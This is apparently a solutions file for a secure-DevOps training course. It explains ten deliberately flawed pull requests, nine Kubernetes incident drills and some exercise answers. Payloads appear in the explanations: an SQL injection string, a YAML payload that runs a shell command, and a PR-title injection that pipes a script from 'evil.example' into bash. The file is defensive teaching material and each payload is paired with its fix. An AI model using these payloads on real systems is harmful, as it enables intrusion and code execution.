# Solutions - spoilers!

Read a section only after you've written down your own answer. Being wrong first and then reading why
is how this sticks.

- [Lab 09 - the ten pull requests](#lab-09---the-ten-pull-requests)
- [Lab 10 - the nine incidents](#lab-10---the-nine-incidents)
- [Selected exercises](#selected-exercises)

---

## Lab 09 - the ten pull requests

### 1. `feature/task-search` - SQL injection

- **Caught by:** `lint` (ruff **S608**), `security` (Bandit **B608** hardcoded_sql_expressions),
  CodeQL (`py/sql-injection`, shows up as the *Code scanning results* check). Three independent layers.
- **Vulnerability:** SQL injection (CWE-89, OWASP Top 10 "Injection"). User input is pasted into SQL
  text with an f-string.
- **Exploit:** as Bob, `q = %' OR '1'='1' --` turns the query into
  `... owner_id = 2 AND title LIKE '%%' OR '1'='1' --%'` -> every task of every user. With `UNION SELECT`
  an attacker can read other tables (the `users` table with token hashes).
- **Fix** - let the database driver handle the value (bound parameter), escape LIKE wildcards, keep the
  owner filter, limit input and output size:

  ```python
  @router.get("/search", response_model=list[TaskOut])
  def search_tasks(
      user: CurrentUser, db: DbSession, q: Annotated[str, Query(min_length=1, max_length=100)]
  ) -> list[Task]:
      escaped = q.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")
      query = (
          select(Task)
          .where(Task.owner_id == user.id, Task.title.ilike(f"%{escaped}%", escape="\\"))
          .order_by(Task.id)
          .limit(100)
      )
      return list(db.scalars(query))
  ```
  (`f"%{escaped}%"` here builds a *value* that is sent separately from the SQL - that's fine. The
  problem was never the LIKE; it was building SQL *text* from input.)
- **Regression test** (`tests/security/test_injection.py`):

  ```python
  def test_search_is_not_injectable(client, alice, bob, alice_task):
      r = client.get("/api/v1/tasks/search", params={"q": "%' OR '1'='1' --"}, headers=bob)
      assert r.status_code == 200
      assert r.json() == []
  ```

### 2. `feature/notifications` - leaked credential, vulnerable dependency, no timeout

- **Caught by:** `security` (**gitleaks** generic-api-key; Bandit **B105** hardcoded password, **B113**
  request without timeout; **pip-audit**: `requests 2.31.0` has several advisories fixed in 2.32.x/2.33),
  `dependency-review` (PR adds a vulnerable package), `lint` (ruff **S105**, **S113**, and **I001**
  import order).
- **Vulnerabilities:**
  1. Hard-coded credential (CWE-798) - anyone with read access to the repo (it's public!) has it.
  2. Known-vulnerable component (OWASP "Vulnerable and Outdated Components" / supply chain).
  3. No timeout (CWE-400): if the chat service hangs, every `POST /tasks` hangs; all workers block;
     the API is down because of a *notification*.
- **The part most people miss:** deleting the line in a new commit does NOT fix the leak. The token is
  in git history (`git log -p`), and on GitHub it may already be in forks, clones and caches. Real
  response: **revoke/rotate the credential at the provider immediately**, then clean history. On an
  unmerged branch you can rewrite it:
  `git switch feature/notifications && git reset --soft main && git commit -m "feat: notifications"`
  (with the fixed code) and `git push --force-with-lease`. gitleaks scans the history of the commit
  under test, so it stays red until the secret is gone from the branch's history.
- **Fix:** token from configuration (a `notify_token: SecretStr | None = None` field in `Settings`,
  mounted from a Kubernetes Secret file), `requests>=2.33` (or httpx), `timeout=3`, and ideally send the
  notification in a background task (`fastapi.BackgroundTasks`) so a slow chat service never slows
  down the API. Count failures in a metric instead of only logging them.

### 3. `feature/yaml-import` - insecure deserialization = remote code execution

- **Caught by:** `lint` (ruff **S506**), `security` (Bandit **B506** yaml_load), CodeQL
  (`py/unsafe-deserialization`).
- **Vulnerability:** CWE-502. `yaml.load(..., Loader=yaml.Loader)` can construct arbitrary Python
  objects. Body `!!python/object/apply:os.system ["id > /tmp/pwned"]` runs a shell command on the
  server. (This was verified while building the lab: the command executes before the request fails.)
- **Blast radius in our cluster:** the attacker runs as UID 10001, on a read-only filesystem, with no
  Kubernetes token, and the NetworkPolicy allows egress only to PostgreSQL and DNS - no downloading
  tools, no calling home. They *can* read the DB password file and talk to the database. Hardening
  doesn't prevent the bug; it limits the damage. That's defense in depth.
- **Fix:** `yaml.safe_load`, validate the shape (a list of mappings, at most N items), limit the body
  size, and since the endpoint does blocking DB work, make it a normal `def` (FastAPI runs it in a
  thread pool) instead of `async def`.
- **Regression test idea:** post the `!!python/object/apply` payload with `os.system` monkeypatched to
  record calls; assert 422 and no calls.

### 4. `chore/simplify-dockerfile` - container hardening regressions

- **Caught by:** `iac` (hadolint **DL3020** ADD instead of COPY - error; warnings DL3008 unpinned apt
  packages, DL3015 no `--no-install-recommends`, DL3009 apt lists not deleted, DL3042 pip cache,
  DL3025 shell-form CMD; Checkov **CKV_DOCKER_2** no HEALTHCHECK, **CKV_DOCKER_3** no USER -> root,
  **CKV_DOCKER_4** ADD). `build` likely fails Trivy too: `python:3.13` (not slim) ships compilers and
  hundreds of extra packages.
- **Hidden problem:** `.dockerignore` was deleted, so `ADD . /srv` copies `.git`, `.env` (your local
  passwords!), `.venv` and tests **into the image**. Anyone who can pull the image can read them, layer
  by layer, even if a later step deletes them.
- **Operational problem:** shell-form `CMD` -> `/bin/sh` is PID 1 and doesn't forward `SIGTERM` ->
  no graceful shutdown -> Kubernetes kills it after 30 s, in-flight requests fail on every deploy.
- **Fix:** revert both files. Need debug tools? Don't bake them into production images; use
  `kubectl debug -it <pod> --image=busybox:1.37 --target=api` (an ephemeral debug container attached to
  the running pod).

### 5. `chore/debug-access-in-cluster` - privileged pods

- **Caught by:** `iac` - **kubeconform** (`readinessprobe` is not a field: the typo means the
  readiness probe silently disappears), **Checkov** (16 failures: CKV_K8S_16 privileged, 17 hostPID,
  19 hostNetwork, 23 root, 20 privilege escalation, 10-13 no requests/limits, 22 writable root FS,
  31 seccomp, 40 low UID ...).
- **Even if CI were skipped:** the namespace has Pod Security Admission `restricted`; the API server
  would reject these pods (`violates PodSecurity "restricted:latest": host namespaces, privileged,
  hostPath volumes, runAsNonRoot != true ...`). Third layer.
- **Why it's critical:** privileged + `hostPath: /` + hostPID = root on the node. Any app bug (like
  #3) becomes a node takeover: other pods' secrets, the node's cloud credentials, the kubelet.
- **Fix:** reject the PR. Debug with `kubectl debug` (ephemeral containers), logs and metrics. If
  limits caused OOMKills, size them from data (Grafana memory per pod vs limit), don't delete them.

### 6. `infra/remote-access-and-reports-bucket` - internet exposure

- **Caught by:** `iac` -> Checkov terraform: **CKV_GCP_2** (SSH from 0.0.0.0/0), **CKV_GCP_3** (RDP),
  **CKV_GCP_134** (PostgreSQL 5432), **CKV_GCP_28** (bucket readable by `allUsers`), plus CKV_GCP_29
  (uniform access), 62 (access logs), 78 (versioning), 114 (public access prevention).
  `terraform validate` passes - it checks syntax, not judgement.
- **Why it matters:** internet-wide scanners find an open port 22 within minutes. Public buckets are
  one of the most common causes of real data leaks.
- **Subtle point:** our nodes have no public IP, so today the rule "does nothing". It's a landmine: the
  first VM with an external IP in this VPC is exposed. Policy-as-code judges *intent*, not just the
  current effect.
- **Fix:** delete the firewall rule; SSH through IAP (`gcloud compute ssh <node> --tunnel-through-iap`,
  already allowed by `allow_iap_ssh` in `network.tf`). For the client: keep the bucket private
  (uniform access, public access prevention, versioning) and send **signed URLs** that expire
  (`gcloud storage sign-url ...`).

### 7. `ci/auto-label-prs` - "pwn request" + script injection

- **Caught by:** `workflows` - **actionlint** ("github.event.pull_request.title is potentially
  untrusted"), **zizmor** (dangerous-triggers, template-injection x2, unpinned-uses, artipacked), and
  Checkov in `iac` (**CKV_GHA_2** shell injection, **CKV2_GHA_1** write-all permissions).
- **The attack:** `pull_request_target` runs in the context of the *base* repo - with a write token and
  secrets - even for PRs from forks. This workflow then checks out the attacker's code *and* pastes the
  attacker-controlled title into a shell script. A fork PR titled
  `fix: x"; curl -s https://evil.example/s.sh | bash; echo "` runs arbitrary code with `write-all`:
  push to main, create releases, steal secrets. Real incidents follow this pattern (Ultralytics
  Dec 2024, tj-actions/changed-files Mar 2025, and the March 2026 Trivy compromise began with a
  privileged token extracted from a misconfigured workflow).
- **Fix:** don't check out code at all, pass untrusted values via `env:`, least privileges, pinned SHA:

  ```yaml
  on:
    pull_request_target:
      types: [opened, edited]
  permissions:
    contents: read
    pull-requests: write
  jobs:
    label:
      runs-on: ubuntu-24.04
      steps:
        - name: Label by title prefix
          env:
            GH_TOKEN: ${{ github.token }}
            TITLE: ${{ github.event.pull_request.title }}
            PR: ${{ github.event.pull_request.number }}
            REPO: ${{ github.repository }}
          run: |
            prefix="${TITLE%%:*}"
            case "$prefix" in
              feat|fix|chore|docs|ci|infra|perf|test) gh pr edit "$PR" --repo "$REPO" --add-label "$prefix" ;;
              *) echo "no label for '$prefix'" ;;
            esac
  ```
  (Or use the official `actions/labeler`, pinned to a SHA.)

### 8. `feature/copy-task` - BOLA / IDOR (green pipeline)

- **Bug:** `db.get(Task, task_id)` loads ANY task by id. Bob calls `POST /api/v1/tasks/1/copy`,
  `/2/copy`, ... and copies everyone's tasks - titles and descriptions - into his account.
  OWASP API Security **API1: Broken Object Level Authorization** (CWE-639). The #1 API vulnerability,
  invisible to every scanner because the code is "correct" Python.
- **Test that exposes it:**

  ```python
  def test_user_cannot_copy_another_users_task(client, alice, bob, alice_task):
      response = client.post(f"/api/v1/tasks/{alice_task['id']}/copy", headers=bob)
      assert response.status_code == 404
      assert client.get("/api/v1/tasks", headers=bob).json() == []
  ```
- **Fix:** `source = _get_owned_task(db, user, task_id)`. Lesson: one secure accessor, used everywhere;
  a review checklist item "every lookup by id is scoped to the owner".

### 9. `feature/complete-all` - missing owner filter on a bulk operation (green pipeline)

- **Bug:** the query selects open tasks of **all users**. Any user marks everyone's tasks done
  (integrity, CWE-285). The developer's test used a single user, so it passed.
- **Test that exposes it:**

  ```python
  def test_complete_all_only_touches_my_tasks(client, alice, bob, alice_task):
      client.post("/api/v1/tasks", json={"title": "Bob's task"}, headers=bob)
      assert client.post("/api/v1/tasks/complete-all", headers=bob).json() == {"completed": 1}
      assert [t["done"] for t in client.get("/api/v1/tasks", headers=alice).json()] == [False]
  ```
- **Fix:** add `Task.owner_id == user.id` to the select (and to the update). Lesson: for every
  multi-user feature, the test needs at least two users.

### 10. `perf/cache-token-lookups` - revoked tokens keep working (green pipeline)

- **Bug:** after `POST /users/me/token/rotate`, the old token stays valid for up to 5 minutes (cached
  hash -> user id), and per replica (each pod has its own cache). Rotation exists precisely for "my
  token leaked" - and it no longer works (CWE-613). Expired entries are never evicted either (slow
  memory leak).
- **Why CI is green:** the *second* commit deleted `test_rotating_a_token_revokes_the_old_one`, calling
  it "flaky". It wasn't flaky - it was doing its job.
- **Fix:** restore the test (it goes red), then remove the cache. The lookup is a unique-index query -
  measure before optimising. If caching were really needed: a short TTL in a *shared* store (Redis)
  with explicit invalidation on rotation.
- **Process fixes:** CODEOWNERS on `tests/` + a ruleset requiring code-owner review; the PR template's
  "no tests deleted without a reason" checkbox; treat flaky tests as bugs (fix or quarantine with a
  ticket), never silent deletion.

---

## Lab 10 - the nine incidents

`maxUnavailable: 0` means many bad rollouts never take down the old pods. Spotting "the rollout is
broken but users are fine" vs "users are down" is part of the skill.

| Scenario | Symptom | How to find it | Mitigation | User impact |
|---|---|---|---|---|
| **crashloop** | new pod `CrashLoopBackOff`, rollout stuck | `logs --previous`: "database not ready" with host `postgress`; `get deploy -o yaml`: an env var `TASKFLOW_DATABASE_URL` overrides the secret file (env beats files in `Settings`) | `kubectl rollout undo` | none (old pods serve) |
| **imagepull** | `ImagePullBackOff` | `describe pod`: "manifest unknown / not found" for tag `v9.9.9-does-not-exist` | `rollout undo` | none |
| **oom** | new pod restarts, `Last State: OOMKilled` | `describe pod`; limit 24Mi vs ~70 MB real usage | `rollout undo`; size limits from data | none |
| **no-endpoints** | port-forward/smoke test fail, `TaskflowDown` fires, pods look healthy | `get endpointslices` empty; Service selector `component: apl` vs pod label `api` | `kubectl apply -k k8s/overlays/local` | **full outage** |
| **netpol** | pods not Ready / crashing, DB timeouts in logs, `TaskflowDown` | `get networkpolicy` - `taskflow-api` missing; `kubectl exec deploy/taskflow -- python -c "import socket; socket.create_connection(('postgres',5432),3)"` times out | `kubectl apply -k ...` | **outage** |
| **errors** | `TaskflowHighErrorRate`, 503s on all API routes | Grafana status panel; `get deploy -o yaml` shows `TASKFLOW_CHAOS_ERROR_RATE=0.3` | `rollout undo` (or `set env ...-`) | **partial (30 %)** |
| **latency** | `TaskflowHighLatency` after 5 min, p95 ~0.9 s | Grafana latency panel; env `TASKFLOW_CHAOS_LATENCY_MS=900` | `rollout undo` | degraded |
| **pending** | new pod `Pending` | `describe pod`: "Insufficient cpu" (request 16 CPUs) | `rollout undo` | none |
| **db-down** | all API pods `0/1 Ready`, `/readyz` 503, `TaskflowNoReadyPods` | `get sts postgres` 0/0; events "scaled down" | `kubectl scale sts/postgres --replicas=1` (data survives on the PVC) | **full outage** - but note the API pods were NOT restarted: liveness doesn't depend on the DB, exactly as designed |

`kubectl diff -k k8s/overlays/local` points at most of these in seconds: it shows exactly how the live
objects differ from git.

---

## Selected exercises

### Lab 02 E1 - blank titles

```python
from pydantic import field_validator


class TaskCreate(BaseModel):
    title: str = Field(min_length=1, max_length=200)
    ...

    @field_validator("title")
    @classmethod
    def title_not_blank(cls, value: str) -> str:
        if not value.strip():
            raise ValueError("title must not be blank")
        return value.strip()
```
Do the same on `TaskUpdate` (the field is optional there: return `None` unchanged).

### Lab 08 - catch invalid overlay config in CI

Add `pyyaml` to `requirements-dev.in` explicitly (don't rely on it arriving via yamllint), re-lock, then
`tests/unit/test_k8s_config.py`:

```python
from pathlib import Path

import pytest
import yaml

from app.config import Settings

ROOT = Path(__file__).resolve().parents[2]


def literals(kustomization: Path) -> dict[str, str]:
    doc = yaml.safe_load(kustomization.read_text())
    values: dict[str, str] = {}
    for gen in doc.get("configMapGenerator", []):
        if gen["name"] == "taskflow-config":
            for item in gen.get("literals", []):
                key, value = item.split("=", 1)
                values[key] = value
    return values


@pytest.mark.parametrize("overlay", ["local", "staging", "production"])
def test_overlay_config_is_valid(overlay: str, monkeypatch: pytest.MonkeyPatch) -> None:
    env = literals(ROOT / "k8s/base/kustomization.yaml") | literals(
        ROOT / f"k8s/overlays/{overlay}/kustomization.yaml"
    )
    for key, value in env.items():
        monkeypatch.setenv(key, value)
    Settings()  # raises ValidationError on e.g. TASKFLOW_ENVIRONMENT=prod
```

### Lab 11 S1 - `log_summary.py`

```python
#!/usr/bin/env python3
"""Summarise TaskFlow JSON access logs from stdin."""

import json
import sys
from collections import Counter, defaultdict


def main() -> int:
    statuses: Counter[int] = Counter()
    durations: dict[str, list[float]] = defaultdict(list)
    for line in sys.stdin:
        try:
            entry = json.loads(line)
        except json.JSONDecodeError:
            continue
        if entry.get("msg") != "request":
            continue
        statuses[entry["status"]] += 1
        durations[entry["route"]].append(entry["duration_ms"])
    total = sum(statuses.values())
    if not total:
        print("no request lines found")
        return 1
    errors = sum(n for s, n in statuses.items() if s >= 500)
    print(f"requests: {total}   5xx ratio: {errors / total:.2%}")
    for status, n in sorted(statuses.items()):
        print(f"  {status}: {n}")
    print("slowest routes (avg ms):")
    for route, values in sorted(durations.items(), key=lambda kv: -sum(kv[1]) / len(kv[1]))[:5]:
        print(f"  {sum(values) / len(values):8.1f}  {route}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

### Lab 11 S2 - `wait-for-url.sh`

```bash
#!/usr/bin/env bash
set -euo pipefail
url="${1:?usage: $0 <url> [timeout_seconds]}"
timeout="${2:-60}"
deadline=$((SECONDS + timeout))
until [[ "$(curl -s -o /dev/null -w '%{http_code}' --max-time 2 "$url" || true)" == "200" ]]; do
  if ((SECONDS >= deadline)); then
    echo "timeout: $url not healthy after ${timeout}s" >&2
    exit 1
  fi
  sleep 2
done
echo "$url is up"
```
(`SECONDS` is a bash built-in counter - no `date` arithmetic needed.)
